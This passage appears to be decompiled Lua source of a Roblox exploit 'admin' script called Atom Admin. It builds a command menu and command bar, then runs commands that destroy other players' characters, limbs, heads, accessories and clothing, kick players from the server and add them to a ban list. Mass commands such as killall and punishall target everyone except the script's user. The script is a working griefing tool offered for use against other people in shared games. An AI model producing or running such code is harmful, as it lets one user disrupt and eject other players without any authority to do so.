                                                                                _TextLabel23.TextSize = 18
                                                                                _UICorner21.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner21.Parent = _TextLabel23
                                                                                _TextLabel24.Name = 'bald'
                                                                                _TextLabel24.Parent = _ScrollingFrame
                                                                                _TextLabel24.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel24.BackgroundTransparency = 0.2
                                                                                _TextLabel24.Position = UDim2.new(-0.00456389459, 0, 0, 0)
                                                                                _TextLabel24.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel24.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel24.Text = 'bald [player]'
                                                                                _TextLabel24.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel24.TextSize = 18
                                                                                _UICorner22.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner22.Parent = _TextLabel24
                                                                                _TextLabel25.Name = 'ragdollall'
                                                                                _TextLabel25.Parent = _ScrollingFrame
                                                                                _TextLabel25.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel25.BackgroundTransparency = 0.2
                                                                                _TextLabel25.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel25.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel25.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel25.Text = 'ragdollall'
                                                                                _TextLabel25.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel25.TextSize = 18
                                                                                _UICorner23.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner23.Parent = _TextLabel25
                                                                                _TextLabel26.Name = 'killall'
                                                                                _TextLabel26.Parent = _ScrollingFrame
                                                                                _TextLabel26.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel26.BackgroundTransparency = 0.2
                                                                                _TextLabel26.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel26.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel26.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel26.Text = 'killall'
                                                                                _TextLabel26.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel26.TextSize = 18
                                                                                _UICorner24.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner24.Parent = _TextLabel26
                                                                                _TextLabel27.Name = 'punishall'
                                                                                _TextLabel27.Parent = _ScrollingFrame
                                                                                _TextLabel27.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel27.BackgroundTransparency = 0.2
                                                                                _TextLabel27.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel27.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel27.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel27.Text = 'punishall'
                                                                                _TextLabel27.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel27.TextSize = 18
                                                                                _UICorner25.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner25.Parent = _TextLabel27
                                                                                _TextLabel28.Name = 'softshutdown'
                                                                                _TextLabel28.Parent = _ScrollingFrame
                                                                                _TextLabel28.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel28.BackgroundTransparency = 0.2
                                                                                _TextLabel28.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel28.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel28.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel28.Text = 'softshutdown'
                                                                                _TextLabel28.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel28.TextSize = 18
                                                                                _UICorner26.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner26.Parent = _TextLabel28
                                                                                _TextLabel29.Name = 'Example'
                                                                                _TextLabel29.Parent = _Frame
                                                                                _TextLabel29.BackgroundColor3 = Color3.fromRGB(47, 47, 47)
                                                                                _TextLabel29.BackgroundTransparency = 0.2
                                                                                _TextLabel29.BorderSizePixel = 0
                                                                                _TextLabel29.Position = UDim2.new(0.0233050846, 0, 0, 0)
                                                                                _TextLabel29.Size = UDim2.new(0, 450, 0, 99)
                                                                                _TextLabel29.Visible = false
                                                                                _TextLabel29.ZIndex = 4
                                                                                _TextLabel29.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel29.Text = 'COMMAND'
                                                                                _TextLabel29.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel29.TextSize = 20
                                                                                _TextLabel29.TextWrapped = true
                                                                                _TextLabel29.TextYAlignment = Enum.TextYAlignment.Top
                                                                                _TextLabel30.Name = 'Empty'
                                                                                _TextLabel30.Parent = _TextLabel29
                                                                                _TextLabel30.AnchorPoint = Vector2.new(0.5, 0)
                                                                                _TextLabel30.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel30.BackgroundTransparency = 1
                                                                                _TextLabel30.Position = UDim2.new(0.508869171, 0, 0.616666675, 10)
                                                                                _TextLabel30.Size = UDim2.new(0, 436, 0, 18)
                                                                                _TextLabel30.ZIndex = 5
                                                                                _TextLabel30.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel30.Text = ''
                                                                                _TextLabel30.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel30.TextScaled = true
                                                                                _TextLabel30.TextSize = 24
                                                                                _TextLabel30.TextWrapped = true
                                                                                _TextLabel30.TextXAlignment = Enum.TextXAlignment.Left
                                                                                _TextLabel31.Name = 'CmdName'
                                                                                _TextLabel31.Parent = _TextLabel29
                                                                                _TextLabel31.AnchorPoint = Vector2.new(0.5, 0)
                                                                                _TextLabel31.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel31.BackgroundTransparency = 1
                                                                                _TextLabel31.Position = UDim2.new(0.5, 0, -0.0833333358, 10)
                                                                                _TextLabel31.Size = UDim2.new(0, 436, 0, 18)
                                                                                _TextLabel31.ZIndex = 5
                                                                                _TextLabel31.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel31.Text = 'Name: Command Name'
                                                                                _TextLabel31.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel31.TextScaled = true
                                                                                _TextLabel31.TextSize = 24
                                                                                _TextLabel31.TextWrapped = true
                                                                                _TextLabel31.TextXAlignment = Enum.TextXAlignment.Left
                                                                                _TextLabel32.Name = 'Description'
                                                                                _TextLabel32.Parent = _TextLabel29
                                                                                _TextLabel32.AnchorPoint = Vector2.new(0.5, 0)
                                                                                _TextLabel32.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel32.BackgroundTransparency = 1
                                                                                _TextLabel32.Position = UDim2.new(0.5, 0, -0.0833333358, 10)
                                                                                _TextLabel32.Size = UDim2.new(0, 436, 0, 18)
                                                                                _TextLabel32.ZIndex = 5
                                                                                _TextLabel32.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel32.Text = 'Description: Description'
                                                                                _TextLabel32.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel32.TextScaled = true
                                                                                _TextLabel32.TextSize = 24
                                                                                _TextLabel32.TextWrapped = true
                                                                                _TextLabel32.TextXAlignment = Enum.TextXAlignment.Left
                                                                                _TextLabel33.Name = 'Aliases'
                                                                                _TextLabel33.Parent = _TextLabel29
                                                                                _TextLabel33.AnchorPoint = Vector2.new(0.5, 0)
                                                                                _TextLabel33.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel33.BackgroundTransparency = 1
                                                                                _TextLabel33.Position = UDim2.new(0.5, 0, -0.0833333358, 10)
                                                                                _TextLabel33.Size = UDim2.new(0, 436, 0, 18)
                                                                                _TextLabel33.ZIndex = 5
                                                                                _TextLabel33.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel33.Text = 'Aliases: None'
                                                                                _TextLabel33.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel33.TextScaled = true
                                                                                _TextLabel33.TextSize = 24
                                                                                _TextLabel33.TextWrapped = true
                                                                                _TextLabel33.TextXAlignment = Enum.TextXAlignment.Left
                                                                                _UIListLayout2.Parent = _TextLabel29
                                                                                _UIListLayout2.HorizontalAlignment = Enum.HorizontalAlignment.Center
                                                                                _UIListLayout2.SortOrder = Enum.SortOrder.LayoutOrder
                                                                                _UIListLayout2.Padding = UDim.new(0, 5)
                                                                                _ScrollingFrame2.Parent = _Frame
                                                                                _ScrollingFrame2.Active = true
                                                                                _ScrollingFrame2.BackgroundColor3 = Color3.fromRGB(73, 71, 191)
                                                                                _ScrollingFrame2.BackgroundTransparency = 1
                                                                                _ScrollingFrame2.BorderSizePixel = 0
                                                                                _ScrollingFrame2.Size = UDim2.new(1, 0, 1, 0)
                                                                                _ScrollingFrame2.Visible = false
                                                                                _ScrollingFrame2.ZIndex = 999999999
                                                                                _ScrollingFrame2.CanvasSize = UDim2.new(1, 0, 2, 0)
                                                                                _TextLabel34.Name = 'list'
                                                                                _TextLabel34.Parent = _ScrollingFrame2
                                                                                _TextLabel34.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel34.BackgroundTransparency = 1
                                                                                _TextLabel34.Size = UDim2.new(0.955600023, 0, 1, 0)
                                                                                _TextLabel34.ZIndex = 2
                                                                                _TextLabel34.Font = Enum.Font.SourceSans
                                                                                _TextLabel34.Text = ''
                                                                                _TextLabel34.TextColor3 = Color3.fromRGB(157, 155, 255)
                                                                                _TextLabel34.TextSize = 15
                                                                                _TextLabel34.TextWrapped = true
                                                                                _TextLabel34.TextXAlignment = Enum.TextXAlignment.Left
                                                                                _TextLabel34.TextYAlignment = Enum.TextYAlignment.Top

                                                                                local function v138()
                                                                                    local _Script = Instance.new('Script', _TextButton)

                                                                                    button = _Script.Parent
                                                                                    window1 = button.Parent

                                                                                    function onClicked(_)
                                                                                        window1:remove()
                                                                                    end

                                                                                    _Script.Parent.MouseButton1Click:connect(onClicked)
                                                                                end

                                                                                coroutine.wrap(v138)()
                                                                            elseif v47[1] == prefix .. 'stopadmin' or v47[1] == prefix .. 'killscript' then
                                                                                u45:Disconnect()
                                                                                u44:Disconnect()
                                                                                u34:Disconnect()
                                                                            end
                                                                        else
                                                                            local v139, v140, v141 = pairs(game:GetService('Players'):GetPlayers())

                                                                            while true do
                                                                                local v142, v143 = v139(v140, v141)

                                                                                if v142 == nil then
                                                                                    break
                                                                                end

                                                                                v141 = v142

                                                                                if v143.Name ~= lplayer.Name then
                                                                                    Destroy(v143.Character)
                                                                                end
                                                                            end
                                                                        end
                                                                    else
                                                                        local v144, v145, v146 = pairs(game:GetService('Players'):GetPlayers())

                                                                        while true do
                                                                            local v147, v148 = v144(v145, v146)

                                                                            if v147 == nil then
                                                                                break
                                                                            end

                                                                            v146 = v147

                                                                            if v148.Name ~= lplayer.Name then
                                                                                if v148.Character:FindFirstChildOfClass('Humanoid').RigType ~= Enum.HumanoidRigType.R6 then
                                                                                    Destroy(v148.Character.Head.Neck)
                                                                                else
                                                                                    Destroy(v148.Character.Torso.Neck)
                                                                                end
                                                                            end
                                                                        end
                                                                    end
                                                                else
                                                                    local v149, v150, v151 = pairs(game:GetService('Players'):GetPlayers())

                                                                    while true do
                                                                        local v152, v153 = v149(v150, v151)

                                                                        if v152 == nil then
                                                                            break
                                                                        end

                                                                        v151 = v152

                                                                        if v153.Name ~= lplayer.Name then
                                                                            Destroy(v153.Character:FindFirstChildOfClass('Humanoid'))
                                                                        end
                                                                    end
                                                                end
                                                            else
                                                                local v154, v155, v156 = pairs(game:GetService('Players'):GetPlayers())

                                                                while true do
                                                                    local v157, v158 = v154(v155, v156)

                                                                    if v157 == nil then
                                                                        break
                                                                    end

                                                                    v156 = v157

                                                                    if v158.Name ~= lplayer.Name then
                                                                        local v159, v160, v161 = pairs(v158.Character:GetChildren())

                                                                        while true do
                                                                            local v162

                                                                            v161, v162 = v159(v160, v161)

                                                                            if v161 == nil then
                                                                                break
                                                                            end
                                                                            if v162:IsA('Accessory') then
                                                                                Destroy(v162)
                                                                            end
                                                                        end
                                                                    end
                                                                end
                                                            end
                                                        else
                                                            local v163, v164, v165 = pairs(game:GetService('Players'):GetPlayers())

                                                            while true do
                                                                local v166, v167 = v163(v164, v165)

                                                                if v166 == nil then
                                                                    break
                                                                end

                                                                v165 = v166

                                                                if v167.Name ~= lplayer.Name then
                                                                    if v167.Character:FindFirstChildOfClass('Humanoid').RigType ~= Enum.HumanoidRigType.R6 then
                                                                        Destroy(v167.Character.LeftUpperArm)
                                                                        Destroy(v167.Character.LeftUpperLeg)
                                                                        Destroy(v167.Character.RightUpperArm)
                                                                        Destroy(v167.Character.RightUpperLeg)
                                                                    else
                                                                        Destroy(v167.Character['Left Arm'])
                                                                        Destroy(v167.Character['Left Leg'])
                                                                        Destroy(v167.Character['Right Arm'])
                                                                        Destroy(v167.Character['Right Leg'])
                                                                    end
                                                                end
                                                            end
                                                        end
                                                    else
                                                        local v168, v169, v170 = pairs(game:GetService('Players'):GetPlayers())

                                                        while true do
                                                            local v171, v172 = v168(v169, v170)

                                                            if v171 == nil then
                                                                break
                                                            end

                                                            v170 = v171

                                                            if v172.Name ~= lplayer.Name then
                                                                Destroy(v172)
                                                            end
                                                        end

                                                        local v173, v174, v175 = pairs(game:GetService('Players'):GetPlayers())

                                                        while true do
                                                            local v176, v177 = v173(v174, v175)

                                                            if v176 == nil then
                                                                break
                                                            end

                                                            v175 = v176

                                                            if v177.Name == lplayer.Name then
                                                                Destroy(v177)
                                                            end
                                                        end
                                                    end
                                                else
                                                    local v178, v179, v180 = pairs(game:GetService('Players'):GetPlayers())

                                                    while true do
                                                        local v181, v182 = v178(v179, v180)

                                                        if v181 == nil then
                                                            break
                                                        end

                                                        v180 = v181

                                                        if v182.Name ~= lplayer.Name then
                                                            Destroy(v182)
                                                        end
                                                    end
                                                end
                                            else
                                                local v183 = u13(tostring(v47[2]):lower())

                                                table.insert(u22, v183.UserId)
                                                Destroy(v183)
                                            end
                                        else
                                            local v184 = u13(tostring(v47[2]):lower())

                                            if v184.Character:FindFirstChildOfClass('Humanoid').RigType ~= Enum.HumanoidRigType.R6 then
                                                Destroy(v184.Character.LeftUpperArm)
                                                Destroy(v184.Character.LeftUpperLeg)
                                                Destroy(v184.Character.RightUpperArm)
                                                Destroy(v184.Character.RightUpperLeg)
                                            else
                                                Destroy(v184.Character['Left Arm'])
                                                Destroy(v184.Character['Left Leg'])
                                                Destroy(v184.Character['Right Arm'])
                                                Destroy(v184.Character['Right Leg'])
                                            end
                                        end
                                    else
                                        local v185 = u13(tostring(v47[2]):lower())

                                        Destroy(v185.Character.HumanoidRootPart)
                                    end
                                else
                                    local v186 = u13(tostring(v47[2]):lower())

                                    workspace.CurrentCamera.CameraSubject = v186.Character.Humanoid
                                end
                            else
                                local v187 = u13(tostring(v47[2]):lower())

                                u6().HumanoidRootPart.CFrame = v187.Character.Humanoid.RootPart.CFrame
                            end
                        else
                            local v188 = u13(tostring(v47[2]):lower())

                            Destroy(v188.Character)
                        end
                    else
                        local v189 = u13(tostring(v47[2]):lower())

                        Destroy(v189)
                    end
                else
                    local v190 = u13(tostring(v47[2]):lower())
                    local v191, v192, v193 = pairs(v190.Character:GetChildren())

                    while true do
                        local v194, v195 = v191(v192, v193)

                        if v194 == nil then
                            break
                        end

                        v193 = v194

                        if v195:IsA('Accessory') then
                            Destroy(v195)
                        end
                    end

                    local v196, v197, v198 = pairs(v190.Character:GetChildren())

                    while true do
                        local v199, v200 = v196(v197, v198)

                        if v199 == nil then
                            break
                        end

                        v198 = v199

                        if v200:IsA('CharacterMesh') then
                            Destroy(v200)
                        end
                    end

                    Destroy(v190.Character:FindFirstChildOfClass('Pants'))
                    Destroy(v190.Character:FindFirstChildOfClass('Shirt'))
                    Destroy(v190.Character:FindFirstChildOfClass('ShirtGraphic'))
                    Destroy(v190.Character['Left Arm'])
                    Destroy(v190.Character['Left Leg'])
                    Destroy(v190.Character['Right Arm'])
                    Destroy(v190.Character['Right Leg'])
                    Destroy(v190.Character.Head:FindFirstChildOfClass('SpecialMesh'))
                    Destroy(v190.Character.Head:FindFirstChildOfClass('Decal'))
                end
            else
                local v201 = u13(tostring(v47[2]):lower())

                if v201.Character:FindFirstChildOfClass('Humanoid').RigType ~= Enum.HumanoidRigType.R6 then
                    Destroy(v201.Character.Head.Neck)
                else
                    Destroy(v201.Character.Torso.Neck)
                end
            end
        else
            local v202 = u13(tostring(v47[2]):lower())

            Destroy(v202.Character:FindFirstChildOfClass('Humanoid'))
        end
    else
        local v203 = u13(tostring(v47[2]):lower())
        local v204, v205, v206 = pairs(v203.Character:GetChildren())

        while true do
            local v207, v208 = v204(v205, v206)

            if v207 == nil then
                break
            end

            v206 = v207

            if v208:IsA('Accessory') then
                Destroy(v208)
            end
        end
    end
end)

local _ScreenGui2 = Instance.new('ScreenGui')
local _Frame2 = Instance.new('Frame')
local _TextBox = Instance.new('TextBox')
local _Frame3 = Instance.new('Frame')
local _TextLabel35 = Instance.new('TextLabel')
local _TextLabel36 = Instance.new('TextLabel')
local _Frame4 = Instance.new('Frame')

_ScreenGui2.Name = 'command bar'
_ScreenGui2.Parent = game.Players.LocalPlayer:WaitForChild('PlayerGui')
_ScreenGui2.ResetOnSpawn = false
_Frame2.Name = 'cmdbar'
_Frame2.Parent = _ScreenGui2
_Frame2.BackgroundColor3 = Color3.fromRGB(73, 71, 191)
_Frame2.BackgroundTransparency = 1
_Frame2.BorderSizePixel = 0
_Frame2.Position = UDim2.new(0.435000002, -345, 0.899999976, 0)
_Frame2.Size = UDim2.new(0, 950, 0, 26)
_Frame2.ZIndex = 2
_TextBox.Name = 'text'
_TextBox.Parent = _Frame2
_TextBox.BackgroundColor3 = Color3.fromRGB(17, 17, 17)
_TextBox.BackgroundTransparency = 0.2
_TextBox.BorderSizePixel = 0
_TextBox.Size = UDim2.new(0, 950, 0, 26)
_TextBox.Font = Enum.Font.SourceSans
_TextBox.PlaceholderText = 'Atom Admin, Click ' .. prefix .. ' To Focus'
_TextBox.Text = ''
_TextBox.TextColor3 = Color3.fromRGB(198, 198, 198)
_TextBox.TextSize = 18
_TextBox.TextXAlignment = Enum.TextXAlignment.Left
_Frame3.Name = 'Focus'
_Frame3.Parent = _TextBox
_Frame3.AnchorPoint = Vector2.new(0, 0.349999994)
_Frame3.BackgroundColor3 = Color3.fromRGB(82, 148, 255)
_Frame3.BackgroundTransparency = 0.2
_Frame3.BorderSizePixel = 0
_Frame3.Position = UDim2.new(0.47300002, 0, 1.02900004, 0)
_Frame3.Size = UDim2.new(0, 0, 0, 5)
_TextLabel35.Name = 'Dilimeter'
_TextLabel35.Parent = _TextBox
_TextLabel35.BackgroundColor3 = Color3.fromRGB(17, 17, 17)
_TextLabel35.BackgroundTransparency = 0.2
_TextLabel35.BorderSizePixel = 0
_TextLabel35.Position = UDim2.new(-0.0380000062, 0, 0, 0)
_TextLabel35.Size = UDim2.new(0, 36, 0, 26)
_TextLabel35.ZIndex = 0
_TextLabel35.Font = Enum.Font.SourceSansBold
_TextLabel35.Text = '>'
_TextLabel35.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextLabel35.TextSize = 20
_TextLabel36.Name = 'SBar'
_TextLabel36.Parent = _TextBox
_TextLabel36.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
_TextLabel36.BackgroundTransparency = 1
_TextLabel36.Size = UDim2.new(1, 0, 1, 0)
_TextLabel36.Font = Enum.Font.SourceSansBold
_TextLabel36.Text = ''
_TextLabel36.TextColor3 = Color3.fromRGB(168, 168, 168)
_TextLabel36.TextSize = 18
_TextLabel36.TextXAlignment = Enum.TextXAlignment.Left
_Frame4.Name = 'color'
_Frame4.Parent = _TextBox
_Frame4.BackgroundColor3 = Color3.fromRGB(0, 155, 255)
_Frame4.BackgroundTransparency = 1
_Frame4.BorderSizePixel = 0
_Frame4.Position = UDim2.new(0.326604396, -345, 0.9630759848, 0)
_Frame4.Size = UDim2.new(0, 984, 0, 3)
_Frame4.ZIndex = 2

_TextBox.Focused:connect(function()
    _TextBox.Text = ''
end)
_TextBox.FocusLost:connect(function(_)
    local _Text = _TextBox.Text

    game.Players:Chat(_Text)

    _TextBox.Text = ''

    for v217 = 0, 1, 0.1 do
        _Frame4.BackgroundTransparency = v217

        wait()
    end
end)
game:GetService('Players').LocalPlayer:GetMouse().KeyDown:connect(function(p218)
    if p218 == ';' then
        _TextBox:CaptureFocus()

        for v219 = 1, 0, -0.1 do
            _Frame4.BackgroundTransparency = v219

            wait()
        end
    end
end)
